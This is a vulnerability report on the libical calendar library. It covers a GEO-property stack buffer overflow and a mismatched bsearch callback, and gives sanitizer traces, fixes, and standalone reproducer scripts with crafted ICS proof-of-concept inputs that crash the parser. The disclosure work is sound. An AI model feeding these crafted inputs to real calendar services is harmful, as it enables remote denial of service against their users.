# libical

**Reproduced from**: oss-fuzz harness / build script / seed corpus in this directory
**Weakness class**: CWE-628
**Upstream report**: [#1361](https://github.com/libical/libical/issues/1361)
**Evidence type**: UBSAN

---


## Finding 1: libical GEO property parsing stack-buffer-overflow (wrong length bound in simple_str_to_doublestr)

- **Severity**: high
- **CWE**: CWE-121 (Stack-based Buffer Overflow); equivalent CWE-787
- **Sanitizer**: AddressSanitizer
- **Location**: `src/libical/src/libical/icalvalue.c:409 in simple_str_to_doublestr (callers icalvalue_new_from_string_with_error, icalvalue.c:586/606; stack object struct icalgeotype geo at icalvalue.c:582)`

**Root cause.** While parsing an iCalendar GEO property, icalvalue_new_from_string_with_error() declares `struct icalgeotype geo` on the stack, whose lat and lon fields are only ICAL_GEO_LEN = 16 bytes each (ical.h:1102, icaltypes.h:26-30). It then calls simple_str_to_doublestr(str, geo.lat, &cur) and simple_str_to_doublestr(cur, geo.lon, &cur) to copy the two number strings around the ';' into those 16-byte fields. The only length guard inside simple_str_to_doublestr() is `if (end - start + 1 > 100) return 1;` (icalvalue.c:393) - the bound is 100 instead of the real buffer size 16 - and the copy loop that follows, `for (i = 0; i < end - from; ++i) result[i] = start[i];` (icalvalue.c:403-410), never consults result's size and writes exactly as many bytes as the input contains. Any digit string of length 17..99 therefore runs off the 32-byte stack object. Measured exact thresholds: the lat number string needs >= 33 digits, or the lon number string >= 17 digits (lat[16] is immediately followed by lon[16], so overflowing lat first clobbers lon before leaving the object). Lengths >= 100 are rejected by the bogus 100-byte guard - so that guard blocks only absurdly long inputs and never prevents the overflow.

**Impact.** Any component that feeds untrusted ICS text to libical is affected: server-side calendar import/sync endpoints, mail clients rendering .ics attachments, CalDAV servers, and web apps built on libical (a calendar invite typically arrives from a totally untrusted sender). The input is a single well-formed GEO property line - no preconditions, no authentication. The consequence is an out-of-bounds stack write that corrupts the locals declared after `geo` in the icalvalue_new_from_string() frame (rt[2992], tt[40], p[104], dur, tr, rst, temp[1024] - all parser scratch buffers), causing at best garbled parsing or an immediate crash (DoS) and at worst corruption of an adjacent pointer or length leading to control-flow hijack. The written bytes are constrained to the character set accepted by the number scanner (digits, '.', '+', '-', plus the locale decimal_point), so arbitrary byte writes are not directly available; the realistic engineering impact is reliable remote denial of service, with RCE requiring combination with another primitive.

**Remediation.** 1) Give simple_str_to_doublestr() an explicit destination size, e.g. `static int simple_str_to_doublestr(const char *from, char *result, size_t result_size, char **to)`, change the guard to `if ((size_t)(end - start) >= result_size) return 1;` (note >=, reserving room for the NUL), and pass sizeof(geo.lat) / sizeof(geo.lon) at the call sites. This is the direction upstream libical took.
2) Short-term hardening: in the ICAL_GEO_VALUE branch of icalvalue.c replace the constant 100 with ICAL_GEO_LEN (16) and validate both number strings before copying.
3) Defensive coding: give every write of variable-length input into a fixed-size struct field an explicit bound; build such paths with _FORTIFY_SOURCE and keep an ASAN regression test.
4) Regression tests: add the three POCs from this report's trigger_paths to the test corpus and assert a long numeric GEO value yields a parse error instead of a crash.

**Reproduction.**

- PoC file: `poc_asan_min.ics (embedded above; recreate with step 1 of reproducer_command)`
- Exit code: `134`

```
Running LLVMFuzzerInitialize ...
continue...
=================================================================
==1664634==ERROR: AddressSanitizer: stack-buffer-overflow on address 0x7b492a2d6040 at pc 0x000000575263 bp 0x7ffd480bf0f0 sp 0x7ffd480bf0e8
WRITE of size 1 at 0x7b492a2d6040 thread T0
    #0 0x000000575262 in simple_str_to_doublestr /src/libical/src/libical/icalvalue.c
    #1 0x00000056fd6c in icalvalue_new_from_string_with_error /src/libical/src/libical/icalvalue.c:606:17
    #2 0x00000056fd6c in icalvalue_new_from_string /src/libical/src/libical/icalvalue.c:764:12
    #3 0x000000532f96 in icalparser_add_line /src/libical/src/libical/icalparser.c:1153:21
    #4 0x00000052fb6d in icalparser_parse /src/libical/src/libical/icalparser.c:638:18
    #5 0x000000536a32 in icalparser_parse_string /src/libical/src/libical/icalparser.c:1355:9
    #6 0x000000513b90 in LLVMFuzzerTestOneInput /src/harness.c:67:32
    #7 0x0000005cee89 in ExecuteFilesOnyByOne /src/aflplusplus/utils/aflpp_driver/aflpp_driver.c:267:7
    #8 0x0000005cec89 in LLVMFuzzerRunDriver /src/aflplusplus/utils/aflpp_driver/aflpp_driver.c
    #9 0x0000005ce82b in main /src/aflplusplus/utils/aflpp_driver/aflpp_driver.c:323:10
    #10 0x7f492ba3dd8f in __libc_start_call_main csu/../sysdeps/nptl/libc_start_call_main.h:58:16
    #11 0x7f492ba3de3f in __libc_start_main csu/../csu/libc-start.c:392:3
    #12 0x00000042c56d in _start (/work

Address 0x7b492a2d6040 is located in stack of thread T0 at offset 64 in frame
    #0 0x00000056ef0f in icalvalue_new_from_string /src/libical/src/libical/icalvalue.c:763

  This frame has 10 object(s):
    [32, 64) 'geo' (line 582) <== Memory access at offset 64 overflows this variable
    [96, 2992) 'rt' (line 629)
    [3120, 3160) 'tt' (line 642)
    [3200, 3240) 'tt' (line 656)
    [3280, 3384) 'p' (line 657)
    [3424, 3448) 'dur' (line 676)
    [3488, 3592) 'p' (line 687)
  
```

**Reproducer command.**

```bash
# ============================================================
# Standalone reproducer for ARVO-47986 -- libical GEO stack-buffer-overflow
# No dependency on this server: any machine with clang + cmake + git works.
# ============================================================
set -e
mkdir -p arvo47986 && cd arvo47986

# --- 1) write the POC (byte-identical to the `poc` field embedded in this report) ---
printf 'BEGIN:VCALENDAR\r\nVERSION:2.0\r\nGEO:1;11111111111111111\r\nEND:VCALENDAR\r\n' > poc.ics
xxd poc.ics   # expect: 4745 4f3a 313b 3131 ... i.e. "GEO:1;" followed by seventeen '1'

# --- 2) fetch libical source ---
git clone --depth 1 --branch v3.0.95 https://github.com/libical/libical.git
# if that tag is unavailable, any 3.0.x works: git clone https://github.com/libical/libical.git
# vulnerable file: src/libical/icalvalue.c, function simple_str_to_doublestr()

# --- 3) build libical with ASAN ---
cmake -S libical -B libical-build \
  -DCMAKE_BUILD_TYPE=RelWithDebInfo -DSTATIC_ONLY=ON -DICAL_GLIB=False \
  -DWITH_CXX_BINDINGS=False -DLIBICAL_BUILD_TESTING=False -DICAL_BUILD_DOCS=False \
  -DGOBJECT_INTROSPECTION=False -DCMAKE_POSITION_INDEPENDENT_CODE=ON \
  -DCMAKE_C_FLAGS="-g -O1 -fsanitize=address -fno-omit-frame-pointer" \
  -DCMAKE_CXX_FLAGS="-g -O1 -fsanitize=address -fno-omit-frame-pointer"
cmake --build libical-build -j"$(nproc)"

# --- 4) write the harness (equivalent to oss-fuzz's libical_fuzzer) ---
cat > repro_libical.c <<'EOF'
#include <stdio.h>
#include <stdlib.h>
#include <libical/ical.h>
int main(int argc, char **argv)
{
    if (argc < 2) return 2;
    FILE *f = fopen(argv[1], "rb"); if (!f) return 2;
    fseek(f, 0, SEEK_END); long n = ftell(f); rewind(f);
    char *buf = (char *)malloc((size_t)n + 1);
    size_t rd = fread(buf, 1, (size_t)n, f); fclose(f); buf[rd] = '\0';
    icalcomponent *c = icalparser_parse_string(buf);
    if (c != NULL) icalcomponent_free(c);
    free(buf);
    return 0;
}
EOF

clang -g -O1 -fsanitize=address -fno-omit-frame-pointer \
  -Ilibical/src -Ilibical/src/libical -Ilibical-build/src -Ilibical-build \
  repro_libical.c libical-build/lib/libical.a -lpthread -lm -o repro_libical

# --- 5) trigger ---
ASAN_OPTIONS=detect_leaks=0:abort_on_error=1:symbolize=1 ./repro_libical poc.ics
# expected: ERROR: AddressSanitizer: stack-buffer-overflow (WRITE of size 1)
#           #0 simple_str_to_doublestr  src/libical/icalvalue.c:409
#           trailing "ABORTING", process exit code 134 (SIGABRT)
#
# Other embedded POCs to try the same way:
#   ground_truth_crash.ics  (84 bytes, 33-digit single run -> offset 64)
#   afl_crashes/id:000011   (252 bytes, 65+96 digit runs -> offset 96)

```

---

## Finding 2: Mismatched function-pointer signature passed to bsearch() from icalparameter_string_to_kind (undefined behavior)

- **Severity**: medium
- **CWE**: CWE-758 (Reliance on Undefined, Unspecified, or Implementation-Defined Behavior)
- **Sanitizer**: UndefinedBehaviorSanitizer (-fsanitize=function, trap mode)
- **Location**: `src/libical/src/libical/icalderivedparameter.c:2566 in icalparameter_string_to_kind (callback icalparameter_compare_kind_map, defined at icalderivedparameter.c:2548)`

**Root cause.** icalparameter_string_to_kind() looks up a parameter name in parameter_map with bsearch(), passing libical's own icalparameter_compare_kind_map(const struct icalparameter_kind_map *a, const struct icalparameter_kind_map *b) after casting it to the `int (*)(const void *, const void *)` type bsearch() expects (icalderivedparameter.c:2566). The two function types are not compatible (the parameters are neither void* nor a compatible type), so making an indirect call through a pointer of the wrong function type is undefined behavior in C. clang's -fsanitize=function detects it at the indirect call site and reports 'Function called with mismatched signature'; this project is built in trap mode (-fno-sanitize-recover=all) as oss-fuzz does, so the check executes __builtin_trap -> SIGILL with no stderr diagnostics, recoverable only via ptrace of the RIP plus llvm-symbolizer. Trigger conditions are trivial: any parameterised content line in the ICS text (e.g. `DTSTART;TZID=UTC:...`) makes icalparser_add_line() call icalparameter_string_to_kind(name) at icalparser.c:912, immediately hitting the UB.

**Impact.** On x86-64 System V the pointer arguments are passed in registers and the callee really does read the two struct icalparameter_kind_map*, so behaviour on this platform looks normal - which is precisely why the defect lay dormant and only surfaces under -fsanitize=function. Real impact: (1) build integrity - any artifact compiled with -fsanitize=function (oss-fuzz, some hardened distribution builds) turns any parameterised ICS line into process death, i.e. a 100% reproducible remote DoS; (2) portability risk - on ABIs that pass arguments differently (certain 32-bit / heterogeneous platforms) or under more aggressive optimisation the call is undefined and may read wrong arguments, produce wrong lookup results, or crash. It is not a memory-corruption primitive and cannot by itself be exploited for code execution.

**Remediation.** 1) Remove the signature mismatch outright: change icalparameter_compare_kind_map to the prototype bsearch() expects, `static int icalparameter_compare_kind_map(const void *a, const void *b) { const struct icalparameter_kind_map *x = a, *y = b; return strcasecmp(x->name, y->name); }`, and delete the cast at the call site (icalderivedparameter.c:2566) so the compiler type-checks the callback instead of being bypassed.
2) Apply the same fix to every comparable bsearch/qsort callback in that file and in the other generated sources (icalderivedproperty.c, icalderivedvalue.c, ... whose origin is the *.in templates), so the fix is not local.
3) CI hardening: keep an -fsanitize=function build and also run the non-trap (recoverable) mode so this class of UB surfaces as a readable diagnostic instead of a silent SIGILL.

**Reproduction.**

- PoC file: `poc_ubsan_min.ics (embedded above; recreate with the reproducer_command)`
- Exit code: `132`

```
Running LLVMFuzzerInitialize ...
continue...
AddressSanitizer:DEADLYSIGNAL
=================================================================
==1664658==ERROR: AddressSanitizer: ILL on unknown address 0x0000005da531 (pc 0x0000005da531 bp 0x7ffecf335a10 sp 0x7ffecf3359d0 T0)
    #0 0x0000005da531 in __clang_trap_msg$Undefined Behavior Sanitizer$Function called with mismatched signature /work/libical-build/src/libical/icalderivedparameter.c
    #1 0x0000005da531 in bsearch /usr/include/x86_64-linux-gnu/bits/stdlib-bsearch.h:33:22
    #2 0x0000005da531 in icalparameter_string_to_kind /work/libical-build/src/libical/icalderivedparameter.c:2566:9
    #3 0x000000539d5a in icalparser_add_line /src/libical/src/libical/icalparser.c:912:20
    #4 0x000000537a2d in icalparser_parse /src/libical/src/libical/icalparser.c:638:18
    #5 0x0000005403a0 in icalparser_parse_string /src/libical/src/libical/icalparser.c:1355:9
    #6 0x000000513bbe in LLVMFuzzerTestOneInput /src/harness.c:67:32
    #7 0x0000005fef39 in ExecuteFilesOnyByOne /src/aflplusplus/utils/aflpp_driver/aflpp_driver.c:267:7
    #8 0x0000005fed39 in LLVMFuzzerRunDriver /src/aflplusplus/utils/aflpp_driver/aflpp_driver.c
    #9 0x0000005fe8db in main /src/aflplusplus/utils/aflpp_driver/aflpp_driver.c:323:10
    #10 0x7f8dc039bd8f in __libc_start_call_main csu/../sysdeps/nptl/libc_start_call_main.h:58:16
    #11 0x7f8dc039be3f in __libc_start_main csu/../csu/libc-start.c:392:3
    #12 0x00000042c58d in _start (/work

==1664658==Register values:
rax = 0x0000000000ff2410  rbx = 0x000000000000001b  rcx = 0x000000000000398c  rdx = 0x0000000000000001  
rdi = 0x00007b8dbe9d5cf0  rsi = 0x0000000000000001  rbp = 0x00007ffecf335a10  rsp = 0x00007ffecf3359d0  
 r8 = 0x00000000006847f8   r9 = 0x00007b8dbe9d5cf0  r10 = 0x0000000000684808  r11 = 0x000000000068481c  
r12 = 0x0000000000000000  r13 = 0x0000000000681008  r14 = 0x000000000066a470  r15
```

**Reproducer command.**

```bash
# ============================================================
# Standalone reproducer for ARVO-47986-UBSAN -- mismatched bsearch callback signature
# ============================================================
set -e
mkdir -p arvo47986-ub && cd arvo47986-ub

printf 'BEGIN:VCALENDAR\r\nVERSION:2.0\r\nBEGIN:VEVENT\r\nUID:1\r\nDTSTART;TZID=UTC:20200101T000000Z\r\nEND:VEVENT\r\nEND:VCALENDAR\r\n' > poc_ubsan.ics

git clone --depth 1 --branch v3.0.95 https://github.com/libical/libical.git

# The key is clang's -fsanitize=function. oss-fuzz/AFL builds it in trap mode,
# so add -fno-sanitize-recover=all: the hit becomes SIGILL with NO stderr text.
cmake -S libical -B libical-build \
  -DCMAKE_BUILD_TYPE=RelWithDebInfo -DSTATIC_ONLY=ON -DICAL_GLIB=False \
  -DWITH_CXX_BINDINGS=False -DLIBICAL_BUILD_TESTING=False -DICAL_BUILD_DOCS=False \
  -DGOBJECT_INTROSPECTION=False -DCMAKE_POSITION_INDEPENDENT_CODE=ON \
  -DCMAKE_C_FLAGS="-g -O1 -fsanitize=function,undefined -fno-sanitize-recover=function" \
  -DCMAKE_CXX_FLAGS="-g -O1 -fsanitize=function,undefined -fno-sanitize-recover=function"
cmake --build libical-build -j"$(nproc)"

cat > repro_libical.c <<'EOF'
#include <stdio.h>
#include <stdlib.h>
#include <libical/ical.h>
int main(int argc, char **argv)
{
    if (argc < 2) return 2;
    FILE *f = fopen(argv[1], "rb"); if (!f) return 2;
    fseek(f, 0, SEEK_END); long n = ftell(f); rewind(f);
    char *buf = (char *)malloc((size_t)n + 1);
    size_t rd = fread(buf, 1, (size_t)n, f); fclose(f); buf[rd] = '\0';
    icalcomponent *c = icalparser_parse_string(buf);
    if (c != NULL) icalcomponent_free(c);
    free(buf);
    return 0;
}
EOF

clang -g -O1 -fsanitize=function,undefined -fno-sanitize-recover=function \
  -Ilibical/src -Ilibical/src/libical -Ilibical-build/src -Ilibical-build \
  repro_libical.c libical-build/lib/libical.a -lpthread -lm -o repro_libical

./repro_libical poc_ubsan.ics
# expected (recoverable mode):
#   runtime error: call to function icalparameter_compare_kind_map through
#   pointer to incorrect function type 'int (*)(const void *, const void *)'
#   icalderivedparameter.c:2566 in icalparameter_string_to_kind, called from bsearch
# in trap mode (-fno-sanitize-recover=all) this shows up as SIGILL, exit code 132

```

---
